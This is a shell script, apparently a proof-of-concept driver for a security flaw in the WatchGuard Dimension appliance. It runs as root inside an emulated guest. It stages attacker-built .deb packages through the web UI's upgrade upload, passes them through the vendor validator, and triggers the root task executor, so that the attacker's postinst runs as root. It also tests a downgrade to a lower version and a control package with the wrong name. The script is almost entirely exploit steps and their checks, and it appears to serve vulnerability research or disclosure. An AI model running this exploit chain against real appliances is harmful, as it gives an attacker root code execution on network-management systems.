#!/bin/sh
# PoC driver -- runs as root inside the emulated WatchGuard Dimension (Ubuntu 20.04 amd64) guest.
export PATH=/usr/sbin:/usr/bin:/sbin:/bin:/opt/watchguard/dimension/bin
export HOME=/root PYTHONPATH=/root/poc
WG=/opt/watchguard/dimension
U=/var/opt/watchguard/dimension/upload
T=/var/opt/watchguard/dimension/system/task-requests
S=/var/opt/watchguard/dimension/system/task-status

echo "### 0. emulated appliance"
id; grep PRETTY_NAME /etc/os-release; uname -srm
echo "cmdline: $(cat /proc/cmdline)"
dmesg 2>/dev/null | grep -i -m2 -E 'hypervisor detected|kvm-clock' | cut -c1-110
grep -m1 'model name' /proc/cpuinfo
$WG/bin/python2.7 -V 2>&1
sha256sum $WG/lib/python2.7/site-packages/wg_wsc/sys_info_api.pyc $WG/bin/wg_system_task.pyc | sed 's#/opt/watchguard/dimension/##'
echo "### 1. appliance state: the genuine package identity is registered in dpkg (models a factory Dimension 2.3.2)"
dpkg -i /root/poc/stub/lsb-watchguard-dimension_2.3.2-752514_amd64.deb 2>&1 | tail -3
dpkg-query -W -f='${Package} ${Version} ${Status}\n' lsb-watchguard-dimension
dpkg -S $WG
echo "### 2. Web UI 'System > Upgrade' upload stage (admin session): vendor validator on attacker-built .deb files"
cp /root/poc/evil/lsb-watchguard-dimension_9.9.9-attacker_amd64.deb     $U/upload.aaaa1.deb
cp /root/poc/evil/lsb-watchguard-dimension_1.0.0-attacker_amd64.deb     $U/upload.aaaa2.deb
cp /root/poc/evil/lsb-watchguard-other_9.9.9-attacker_amd64.deb         $U/upload.aaaa3.deb
$WG/bin/python2.7 /root/poc/ui_stage.py $U/upload.aaaa1.deb $U/upload.aaaa2.deb $U/upload.aaaa3.deb
ls $T
echo "### 3. root task executor: vendor entry point wg_event.sh task-request -> wg_system_task.pyc dpkg-install"
$WG/bin/wg_event.sh task-request $T/dpkg-install.poc-uuid-aaaa1.json create; echo "wg_event.sh rc=$?"
echo "--- task status file:"; cat $S/dpkg-install.poc-uuid-aaaa1.json; echo
echo "--- proof written by the attacker's postinst:"; cat /etc/watchguard_dimension_poc_proof
echo "--- attacker package is now installed:"; dpkg-query -W -f='${Package} ${Version} ${Status}\n' lsb-watchguard-dimension
echo "--- upgrade file removed after 'complete' (wg_system_task.py:410-412):"; ls -la $U | grep -c 'upload.aaaa1.deb'
echo "### 4. anti-rollback check: same path with a LOWER version (1.0.0-attacker)"
$WG/bin/wg_event.sh task-request $T/dpkg-install.poc-uuid-aaaa2.json create; echo "wg_event.sh rc=$?"
cat $S/dpkg-install.poc-uuid-aaaa2.json; echo
cat /etc/watchguard_dimension_poc_downgrade
dpkg-query -W -f='${Package} ${Version} ${Status}\n' lsb-watchguard-dimension
echo "### 5. control: wrong-name package must never have been installed"
ls /etc/watchguard_dimension_poc_wrongname 2>&1; dpkg-query -W lsb-watchguard-other 2>&1
echo "### PoC finished"
